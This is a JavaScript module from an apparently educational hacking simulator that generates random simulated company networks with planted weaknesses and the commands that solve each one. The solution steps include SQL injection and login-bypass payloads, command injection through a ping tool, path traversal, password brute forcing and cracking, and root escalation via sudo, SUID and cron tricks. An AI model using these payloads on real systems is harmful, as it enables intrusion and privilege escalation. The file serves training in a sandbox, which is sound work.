import { newWorld, attacker, detectors, customers, cron, WORDS, ShopSite, PageSite } from '../engine/kit.js';
import { md5 } from '../engine/util.js';
import { Rng } from '../progress/rng.js';
import { rootOnly, START } from './helpers.js';

/* Random networks for TAyriBox. A code such as K7QF-3 is the whole network: the letters are the
   seed, the last digit is the number of machines. Every machine has a way in and a way to root,
   picked from the lists below, and each trick brings the commands that solve it. Those commands
   are what "Show me how" prints and what test/random.mjs types. */

export const SIZES = [2, 3, 4];
const LETTERS = 'ABCDEFGHJKMNPQRSTUVWXYZ23456789',
  LIST = '/usr/share/wordlists/common.txt',
  DIRLIST = '/usr/share/wordlists/dirs.txt';

/* what somebody typed, as a code, or null */
export function readCode(s) {
  const m = String(s || '')
    .trim()
    .toUpperCase()
    .match(/^([A-Z0-9]{4})[\s-]?([2-4])$/);
  return m && `${m[1]}-${m[2]}`;
}
/* `recent` holds the last ways in, so two networks in a row never start the same */
export function newCode(size = 3, recent = [], random = Math.random) {
  for (;;) {
    const code = `${Array.from({ length: 4 }, () => LETTERS[Math.floor(random() * LETTERS.length)]).join('')}-${size}`;
    if (!recent.includes(planOf(code).entry)) return code;
  }
}
/* which tricks a network uses */
export function planOf(code) {
  const size = +code.at(-1),
    r = new Rng(`plan ${code}`);
  return {
    size,
    entry: r.pick(Object.keys(ENTRY)),
    moves: r.some(Object.keys(MOVE), size - 1),
    roots: r.some(Object.keys(ROOT), size),
  };
}

const PEOPLE =
    'mika tessa omar lena pavel ruth joris anya felix ines carlo dana emil greta hugo iris jonas kira leo maya nils petra'.split(
      ' ',
    ),
  COMPANIES = 'birchline northquay saltmarsh copperleaf hillgate fernworks lakeside redbarn stonebridge windmere'.split(
    ' ',
  ),
  INNER = [
    ['files', 'File server'],
    ['db', 'Database'],
    ['build', 'Build server'],
    ['hr', 'Staff records'],
    ['backup', 'Backup server'],
    ['mail', 'Mail server'],
    ['print', 'Print server'],
    ['stock', 'Warehouse'],
  ];
const SAFE = {
  unsafe_sql: 'no',
  escape_html: 'yes',
  check_invoice_owner: 'yes',
  safe_downloads: 'yes',
  ping_tool: 'off',
};
const keyFile = (id) => `-----BEGIN OPENSSH PRIVATE KEY-----\n${id}\n-----END OPENSSH PRIVATE KEY-----\n`;
const text = (body) => ({ body, headers: { 'Content-Type': 'text/plain' } });
const login = (who, ip, pass) => ({ c: `ssh ${who}@${ip}`, a: [pass] });
/* a folder the web server lists, with and without the slash at the end */
const folder = (path, files) => {
  const body = `<h1>Index of ${path}</h1>\n${Object.keys(files)
    .map((n) => `<a href="${path}/${n}">${n}</a>`)
    .join('\n')}\n`;
  return {
    [path]: { body },
    [`${path}/`]: { body },
    ...Object.fromEntries(Object.entries(files).map(([n, c]) => [`${path}/${n}`, text(c)])),
  };
};
const webPort = (site, port = 80) => ({ name: 'nginx', port, site });
const shop = (h, conf = {}, site = {}) => {
  h.site = new ShopSite({ secret: 'Nothing new today.', users: [], ...site });
  h.services.push(webPort(h.site));
  Object.assign(h.files, ShopSite.files({ ...SAFE, ...conf }));
  h.shop = true;
};
const office = (h, net, body = '', routes = {}) =>
  h.services.push(
    webPort(
      new PageSite({
        '/': `<h1>${net.company}</h1>\n<p>We are moving to a new website. Write to info@${net.domain} until it is ready.</p>\n${body}`,
        ...routes,
      }),
    ),
  );
const user = (h, pass, more = {}) => {
  h.users[h.user] = { pass, ...more };
};
/* crack one hash on your own machine */
const crackAt = (line) => [
  { c: `echo '${line}' > hash.txt`, desk: true },
  { c: `john --wordlist=${LIST} hash.txt`, desk: true },
];

/* ---- ways in from outside ---- */
const ENTRY = {
  backup(h, net) {
    const pass = net.strong();
    user(h, pass);
    shop(h, {}, { backup: `Before the move, try the login on the new server:\n  ${h.user} / ${pass}\n` });
    return {
      say: 'The website has a folder that no page links to, and somebody left a login in it.',
      steps: [
        `gobuster dir -u http://${h.ip} -w ${DIRLIST}`,
        `curl http://${h.ip}/backup`,
        `curl http://${h.ip}/backup/notes.txt`,
        login(h.user, h.ip, pass),
      ],
    };
  },
  download(h, net) {
    const pass = net.strong();
    user(h, pass, { gecos: 'Web developer' });
    shop(h, { safe_downloads: 'no' });
    h.files['/var/www/shop/config.php'] = {
      c: `<?php\n// ${h.user}: same password as my login, will change it later\n$db_user = "shop";\n$db_pass = "${pass}";\n`,
      owner: 'www-data',
      mode: 0o640,
    };
    return {
      say: 'The manual download does not check the file name, so it hands out the settings of the shop as well.',
      steps: [`curl http://${h.ip}/`, `curl "http://${h.ip}/download?file=../config.php"`, login(h.user, h.ip, pass)],
    };
  },
  database(h, net) {
    const pass = net.weak();
    user(h, pass);
    shop(
      h,
      { unsafe_sql: 'yes' },
      {
        users: [
          { name: 'admin', pass: net.strong(), role: 'admin' },
          { name: h.user, pass, role: 'staff' },
        ],
      },
    );
    return {
      say: 'The product page glues your text into its database query, so it can be made to print the user table. One of those passwords is weak, and its owner uses it twice.',
      steps: [
        `curl "http://${h.ip}/products?category='"`,
        {
          c: `curl -G --data-urlencode "category=' UNION SELECT id,name,password FROM users--" http://${h.ip}/products`,
          see: new RegExp(md5(pass)),
        },
        ...crackAt(`${h.user}:${md5(pass)}`),
        login(h.user, h.ip, pass),
      ],
    };
  },
  supplier(h, net) {
    const pass = net.strong();
    user(h, pass);
    shop(h, { unsafe_sql: 'yes', ping_tool: 'on' }, { users: [{ name: 'admin', pass: net.strong(), role: 'admin' }] });
    h.files['/var/www/handover.txt'] = {
      c: `Server login for the night shift: ${h.user} / ${pass}\n`,
      owner: 'www-data',
      mode: 0o640,
    };
    return {
      say: 'The login form can be talked out of asking for a password. Behind it is a ping tool that runs whatever follows a semicolon.',
      steps: [
        { c: `curl -i -d "user=admin'--" -d "pass=x" http://${h.ip}/login`, see: /session=/ },
        `curl -b "session=COOKIE" http://${h.ip}/admin`,
        `curl -b "session=COOKIE" --data-urlencode "host=127.0.0.1; ls /var/www" http://${h.ip}/admin/ping`,
        `curl -b "session=COOKIE" --data-urlencode "host=127.0.0.1; cat /var/www/handover.txt" http://${h.ip}/admin/ping`,
        login(h.user, h.ip, pass),
      ],
    };
  },
  ping(h, net) {
    const id = `KEY-${h.name}-${net.r.int(1000, 9999)}`;
    user(h, net.strong(), { keys: [`${id} ${h.user}@${h.name}`] });
    shop(
      h,
      { ping_tool: 'on' },
      { openPing: true, comment: 'TODO: put /admin/ping behind the login, it is open to everybody' },
    );
    h.files[`/var/www/keys/${h.user}.key`] = { c: keyFile(id), owner: 'www-data', mode: 0o600 };
    return {
      say: 'A comment in the page gives away an open ping tool. It runs whatever follows a semicolon, and the web server can read a login key.',
      steps: [
        `curl http://${h.ip}/`,
        `curl --data-urlencode "host=127.0.0.1; ls /var/www/keys" http://${h.ip}/admin/ping`,
        `curl -o entry.key --data-urlencode "host=127.0.0.1; cat /var/www/keys/${h.user}.key" http://${h.ip}/admin/ping`,
        'chmod 600 entry.key',
        `ssh -i entry.key ${h.user}@${h.ip}`,
      ],
    };
  },
  invoice(h, net) {
    const pass = net.strong(),
      first = net.r.int(1100, 8800),
      far = net.r.int(3, 7);
    user(h, pass);
    shop(
      h,
      { check_invoice_owner: 'no' },
      {
        users: [
          { name: 'admin', pass: net.strong(), role: 'admin' },
          { name: 'demo', pass: 'demo', role: 'customer' },
        ],
        comment: 'for testers: log in as demo, password demo',
        invoices: [
          [first, 'demo', '12.00', '-', ''],
          ...net.r
            .some(PEOPLE, far - 1)
            .map((n, i) => [first + i + 1, n, `${net.r.int(20, 240)}.50`, `**** ${net.r.int(1000, 9999)}`, '']),
          [first + far, 'admin', '0.00', '-', `Hosting. Server login: ${h.user} / ${pass}`],
        ],
      },
    );
    return {
      say: 'The shop shows an invoice to anybody who knows its number. Log in as the test customer and count up from your own.',
      steps: [
        `curl http://${h.ip}/`,
        { c: `curl -i -d "user=demo&pass=demo" http://${h.ip}/login`, see: /session=/ },
        `curl -b "session=COOKIE" http://${h.ip}/`,
        `curl -b "session=COOKIE" "http://${h.ip}/invoice?id=${first + 1}"`,
        `curl -b "session=COOKIE" "http://${h.ip}/invoice?id=${first + far}"`,
        login(h.user, h.ip, pass),
      ],
    };
  },
  guess(h, net) {
    const pass = net.r.pick(WORDS.slice(10, 90));
    user(h, pass);
    office(h, net, `<!-- page by ${h.user}, who also looks after this server -->`);
    return {
      say: 'The page names the person who runs the server, and their password is in every wordlist.',
      steps: [
        `curl http://${h.ip}/`,
        { c: `hydra -l ${h.user} -P ${LIST} ssh://${h.ip}`, see: new RegExp(`password: ${pass}`) },
        login(h.user, h.ip, pass),
      ],
    };
  },
  oldkey(h, net) {
    const id = `KEY-${h.user}-${net.r.int(1000, 9999)}`;
    user(h, net.strong(), { keys: [`${id} ${h.user}@laptop`] });
    office(
      h,
      net,
      '',
      folder('/old', {
        'README.txt': `Copied here for the move. The key logs in as ${h.user}.\n`,
        'login.key': keyFile(id),
      }),
    );
    return {
      say: 'An old folder on the website still holds a private login key.',
      steps: [
        `gobuster dir -u http://${h.ip} -w ${DIRLIST}`,
        `curl http://${h.ip}/old`,
        `curl http://${h.ip}/old/README.txt`,
        `curl -o entry.key http://${h.ip}/old/login.key`,
        'chmod 600 entry.key',
        `ssh -i entry.key ${h.user}@${h.ip}`,
      ],
    };
  },
  highport(h, net) {
    const pass = net.strong(),
      port = net.r.pick([7070, 8181, 9090, 18080, 28017]);
    user(h, pass);
    office(h, net);
    const list = folder('', { 'setup.txt': `Test copy, not for visitors.\nLogin: ${h.user}\nPassword: ${pass}\n` });
    h.services.push({
      ...webPort(new PageSite({ '/': list['/'], '/setup.txt': list['/setup.txt'] }), port),
      name: 'staging',
      product: 'nginx',
      version: '1.14.0',
      user: 'www-data',
    });
    return {
      say: 'A second, forgotten website listens on a port that an ordinary scan skips.',
      steps: [
        { c: `nmap -p- ${h.ip}`, see: new RegExp(`${port}/tcp`) },
        `curl http://${h.ip}:${port}/`,
        `curl http://${h.ip}:${port}/setup.txt`,
        login(h.user, h.ip, pass),
      ],
    };
  },
  zone(h, net) {
    const pass = net.strong();
    user(h, pass);
    office(h, net);
    h.services.push({ name: 'dns', product: 'BIND', version: '9.18', port: 53 });
    net.zone = { [`setup.${net.domain}`]: [['TXT', `first login ${h.user} ${pass}`]] };
    return {
      say: 'The name server gives its whole list to anybody who asks, and there is a login in one of the records.',
      steps: [
        `nmap ${h.ip}`,
        `curl http://${h.ip}/`,
        { c: `dig @${h.ip} ${net.domain} AXFR`, see: new RegExp(pass) },
        login(h.user, h.ip, pass),
      ],
    };
  },
};

/* ---- ways from a machine you own to the next one ---- */
const MOVE = {
  key(from, to, net) {
    const id = `KEY-${to.name}-${net.r.int(1000, 9999)}`,
      file = `/home/${from.user}/.ssh/${to.name}_key`;
    user(to, net.strong(), { keys: [`${id} ${from.user}@${from.name}`] });
    from.files[file] = { c: keyFile(id), owner: from.user, mode: 0o600 };
    from.files[`/home/${from.user}/copy-notes.txt`] = {
      c: `The nightly copy goes to ${to.name}. To look at it by hand:\n  ssh -i ${file} ${to.user}@${to.name}\n`,
      owner: from.user,
    };
    return {
      say: `${from.user} keeps a login key for ${to.name}, and a note on how to use it.`,
      steps: [`cat /home/${from.user}/copy-notes.txt`, `ssh -i ${file} ${to.user}@${to.name}`],
    };
  },
  script(from, to, net) {
    const pass = net.strong(),
      file = `/opt/scripts/sync-${to.name}.sh`;
    user(to, pass);
    from.files[file] = {
      c: `#!/bin/bash\n# copies the reports to ${to.name} every evening\nHOST=${to.name}\nLOGIN=${to.user}\nPASSWORD='${pass}'\n`,
      owner: 'root',
      mode: 0o700,
    };
    return {
      say: `A script that only root can read has the login for ${to.name} written in it.`,
      steps: ['ls -l /opt/scripts', `cat ${file}`, login(to.user, to.name, pass)],
    };
  },
  samepass(from, to, net) {
    const pass = net.weak(),
      who = to.user;
    user(to, pass);
    from.users[who] = { pass };
    from.files[`/home/${who}/todo.txt`] = {
      c: `- clean up ${to.name}\n- get a password manager, I cannot keep using one password for every server\n`,
      owner: who,
      mode: 0o600,
    };
    return {
      say: `${who} has an account on both machines and one weak password for everything. Root can read its hash.`,
      steps: [
        `cat /home/${who}/todo.txt`,
        { c: `grep ${who} /etc/shadow`, see: /\$sim\$/ },
        (w) => crackAt(shadowLine(w.hosts[from.name], who)),
        login(who, to.name, pass),
      ],
    };
  },
  wiki(from, to, net) {
    const pass = net.strong(),
      list = folder('/servers', { 'logins.txt': `${to.name}  ${to.user}  ${pass}\n` });
    user(to, pass);
    to.services.push(
      webPort(
        new PageSite({
          '/': '<h1>Staff pages</h1>\n<p>Only for people in the office.</p>\n<a href="/servers">servers</a>\n',
          ...list,
        }),
        8080,
      ),
    );
    from.files[`/home/${from.user}/links.txt`] = { c: `staff pages: http://${to.name}:8080/\n`, owner: from.user };
    return {
      say: `${to.name} runs staff pages that trust everybody inside the network, and you are inside now.`,
      steps: [
        `cat /home/${from.user}/links.txt`,
        `curl http://${to.name}:8080/`,
        `curl http://${to.name}:8080/servers`,
        `curl http://${to.name}:8080/servers/logins.txt`,
        login(to.user, to.name, pass),
      ],
    };
  },
  tool(from, to, net) {
    const pass = net.strong();
    user(to, pass);
    shop(to, { ping_tool: 'on' }, { openPing: true });
    to.files['/var/www/shop/config.php'] = {
      c: `<?php\n$db_user = "${to.user}";\n$db_pass = "${pass}"; // also the server login\n`,
      owner: 'www-data',
      mode: 0o640,
    };
    from.files[`/home/${from.user}/network-help.txt`] = {
      c: `Line down? Test it from here first:\n  http://${to.name}/admin/ping   (no login needed inside the office)\n`,
      owner: from.user,
    };
    return {
      say: `${to.name} has a ping tool for the office that runs whatever follows a semicolon.`,
      steps: [
        `cat /home/${from.user}/network-help.txt`,
        `curl --data-urlencode "host=127.0.0.1; ls /var/www/shop" http://${to.name}/admin/ping`,
        `curl --data-urlencode "host=127.0.0.1; cat /var/www/shop/config.php" http://${to.name}/admin/ping`,
        login(to.user, to.name, pass),
      ],
    };
  },
  history(from, to, net) {
    const pass = net.strong();
    user(to, pass);
    from.files['/root/.bash_history'] = rootOnly(
      `df -h\nssh ${to.user}@${to.name}\n${pass}\nsystemctl status ssh\nexit\n`,
    );
    return {
      say: `The administrator logged in to ${to.name} and once typed the password a line too late. The history of root kept it.`,
      steps: ['cat /root/.bash_history', login(to.user, to.name, pass)],
    };
  },
};

/* ---- ways from a user to root ---- */
const mayRun = (h, program) => h.sudoers.push(`${h.user} ALL=(ALL) NOPASSWD: /usr/bin/${program}`);
const ROOT = {
  sudofind(h) {
    mayRun(h, 'find');
    return {
      say: '`sudo -l` allows find as root, and find can start other programs.',
      steps: ['sudo -l', 'sudo find /etc/hostname -exec /bin/bash \\;'],
    };
  },
  sudotee(h) {
    mayRun(h, 'tee');
    return {
      say: '`sudo -l` allows tee as root. It writes its input into any file, the list of sudo rules included.',
      steps: ['sudo -l', `echo '${h.user} ALL=(ALL) NOPASSWD: ALL' | sudo tee -a /etc/sudoers`, 'sudo -i'],
    };
  },
  sudochmod(h) {
    mayRun(h, 'chmod');
    return {
      say: '`sudo -l` allows chmod as root. With the SUID bit on bash, every shell can run as root.',
      steps: ['sudo -l', 'sudo chmod 4755 /bin/bash', '/bin/bash -p'],
    };
  },
  suidfind(h) {
    h.suid.push('/usr/bin/find');
    return {
      say: 'find carries the SUID bit, so it runs as root, and it can start other programs.',
      steps: ['find / -perm -4000', 'find /etc/hostname -exec /bin/bash -p \\;'],
    };
  },
  suidshell(h, net) {
    const path = `/${net.r.pick(['opt/support', 'usr/local/bin', 'srv/tools'])}/${net.r.pick(['rescue', 'fixperms', 'maint'])}`;
    h.files[path] = { c: '\x7fELF bash', mode: 0o4755 };
    return {
      say: 'Somebody left a copy of bash with the SUID bit on it.',
      steps: ['find / -perm -4000', `${path} -p`],
    };
  },
  cronjob(h, net) {
    const job = net.r.pick(['cleanup', 'rotate', 'report']),
      path = `/opt/jobs/${job}.sh`;
    h.cron = true;
    h.files[`/etc/cron.d/${job}`] = { c: `* * * * * root ${path}\n` };
    h.files[path] = { c: '#!/bin/bash\nrm -f /tmp/old.log\n', mode: 0o777 };
    return {
      say: 'Root runs a script every few seconds, and everybody may change that script.',
      steps: [
        'cat /etc/cron.d/*',
        `ls -l ${path}`,
        `echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> ${path}`,
        { c: 'ls -l /tmp', see: /rws.*rootbash/, again: true },
        '/tmp/rootbash -p',
      ],
    };
  },
  shadow(h, net) {
    const pass = net.weak();
    h.rootPass = pass;
    h.openShadow = true;
    return {
      say: 'A copy of the password file lies in /var/backups for everybody to read, and the password of root is weak.',
      steps: [
        'ls -l /var/backups',
        { c: 'cat /var/backups/shadow.bak', see: /root:\$sim\$/ },
        (w) => crackAt(shadowLine(w.hosts[h.name], 'root')),
        { c: 'su root', a: [pass] },
      ],
    };
  },
  typed(h, net) {
    h.rootPass = net.strong();
    h.files[`/home/${h.user}/.bash_history`] = {
      c: `ls\ncd /srv\nsu root\n${h.rootPass}\nsu root\nexit\n`,
      owner: h.user,
      mode: 0o600,
    };
    return {
      say: `${h.user} once typed the root password at the wrong moment, and the history kept it.`,
      steps: ['ls -la ~', 'cat ~/.bash_history', { c: 'su root', a: [h.rootPass] }],
    };
  },
  rootkey(h, net) {
    const id = `KEY-root-${h.name}-${net.r.int(1000, 9999)}`;
    h.files['/root/.ssh/authorized_keys'] = rootOnly(`ssh-ed25519 ${id} root@${h.name}\n`);
    h.files['/var/backups/root_key'] = { c: keyFile(id), mode: 0o644 };
    return {
      say: 'A backup of the login key of root can be read by everybody. SSH wants a private copy of it.',
      steps: [
        'ls -l /var/backups',
        'cp /var/backups/root_key /tmp/rk',
        'chmod 600 /tmp/rk',
        'ssh -i /tmp/rk root@localhost',
      ],
    };
  },
};
const shadowLine = (host, who) =>
  host.fs
    .read('/etc/shadow')
    .split('\n')
    .find((l) => l.startsWith(who + ':'))
    .split(':')
    .slice(0, 2)
    .join(':');
export const TRICKS = { entry: Object.keys(ENTRY), moves: Object.keys(MOVE), roots: Object.keys(ROOT) };

export function buildRandom(code, { speed = 1 } = {}) {
  const r = new Rng(`net ${code}`),
    plan = planOf(code),
    w = newWorld({ speed }),
    name = r.pick(COMPANIES);
  const used = new Set();
  const once = (make) => {
    for (;;) {
      const v = make();
      if (!used.has(v)) return used.add(v) && v;
    }
  };
  const net = {
    r,
    company: name[0].toUpperCase() + name.slice(1),
    domain: `${name}.lab`,
    strong: () =>
      once(
        () =>
          `${r.pick(['Copper', 'Velvet', 'Quartz', 'Maple', 'Harbor'])}-${r.pick(['otter', 'lantern', 'anvil', 'comet', 'thistle'])}-${r.int(100, 999)}-${r.pick(['kite', 'moss', 'drum', 'fern'])}`,
      ),
    weak: () => once(() => r.pick(WORDS.slice(30))),
  };
  const flag = () => `FLAG{${Array.from({ length: 12 }, () => '0123456789abcdef'[r.int(0, 15)]).join('')}}`;
  const subnet = () => once(() => `10.${r.int(20, 220)}.${r.int(1, 250)}`),
    address = (n) => once(() => `${n}.${r.int(10, 240)}`);

  /* 1. the machines and the cables: each one shares a network with the one before it */
  const people = r.some(PEOPLE, plan.size),
    inner = r.some(INNER, plan.size - 1),
    outside = subnet();
  const hosts = people.map((who, i) => ({
    name: i ? inner[i - 1][0] + '01' : 'web01',
    role: i ? inner[i - 1][1] : 'Web server',
    user: who,
    users: {},
    sudoers: [],
    services: [{ name: 'ssh' }],
    files: {},
    suid: [],
    ips: [],
  }));
  hosts[0].ips.push(address(outside));
  const deepAt = r.int(1, plan.size - 1); // at least one machine is out of your reach at first
  hosts.forEach((h, i) => {
    if (!i) return;
    const before = hosts[i - 1];
    if (i === deepAt || r.next() < 0.3) before.ips.push(address(subnet()));
    h.ips.push(address(before.ips.at(-1).split('.').slice(0, 3).join('.')));
  });
  for (const h of hosts) h.ip = h.ips[0];

  /* 2. the weak spots, and the flags behind them */
  const stages = [],
    targets = [];
  const stage = (h, title, { say, steps }, path, owner) => {
    const f = flag();
    h.files[path] = { c: `${f}\n`, owner, mode: 0o600 };
    targets.push({ host: h.name, name: title, flag: f });
    stages.push({ flag: f, title, say, steps: [...steps, `cat ${path}`] });
  };
  hosts.forEach((h, i) => {
    const way = i ? MOVE[plan.moves[i - 1]](hosts[i - 1], h, net) : ENTRY[plan.entry](h, net);
    if (!i) way.steps.unshift(`nmap -sn ${outside}.0/24`);
    stage(h, `${h.name}: get in`, way, `/home/${h.user}/user.txt`, h.user);
    stage(h, `${h.name}: become root`, ROOT[plan.roots[i]](h, net), '/root/root.txt', 'root');
  });

  /* 3. build it */
  attacker(w);
  w.routes = { '10.10.14': [outside], [outside]: ['10.10.14', '198.51.100'], '198.51.100': [outside] };
  for (const h of hosts) {
    const host = w.addHost({
      name: h.name,
      role: h.role,
      ips: h.ips,
      users: h.users,
      sudoers: h.sudoers,
      services: h.services,
      files: h.files,
      rootPass: h.rootPass,
      dns: h === hosts[0] ? [net.domain, `www.${net.domain}`] : [`${h.name}.${net.domain}`],
    });
    if (h.site) {
      host.site = h.site;
      h.site.reload(host);
    }
    for (const p of h.suid) host.fs.get(p).mode = 0o4755;
    if (h.openShadow) host.fs.put('/var/backups/shadow.bak', host.fs.read('/etc/shadow'), { mode: 0o644 });
    if (h.cron) cron(w, host, 9000);
  }
  w.axfr = !!net.zone;
  w.zone = {
    [net.domain]: [
      ['NS', `ns1.${net.domain}`],
      ['A', hosts[0].ip],
    ],
    [`ns1.${net.domain}`]: [['A', hosts[0].ip]],
    ...net.zone,
  };
  w.whois = { [net.domain]: `Domain: ${net.domain}\nRegistrant: ${net.company} (simulated)\n` };
  for (const s of stages)
    s.steps = s.steps.flatMap((x) => (typeof x === 'function' ? x(w) : x)).map((x) => (x.c ? x : { c: x }));
  detectors(w);
  if (hosts[0].shop) customers(w, `http://${net.domain}`);

  /* 4. the map shows a machine once you can reach it from somewhere you have been */
  w.cables = hosts.slice(1).map((h, i) => [hosts[i].name, h.name]);
  w.unseen = new Set(hosts.filter((h) => !h.ips.some((ip) => ip.startsWith(outside + '.'))).map((h) => h.name));
  w.on((e) => {
    if (!['login', 'priv', 'revshell'].includes(e.type) || w.unseen.has(e.host)) return;
    const near = w.cables.filter((c) => c[0] === e.host && w.unseen.delete(c[1]));
    if (near.length) w.emit('hosts');
  });
  return {
    w,
    ...START,
    code,
    plan,
    targets,
    stages,
    flags: targets.map((t) => t.flag),
    range: `${outside}.0/24`,
    staff: hosts.map((h) => ({ host: h.name, user: h.user, ip: h.ip })),
  };
}
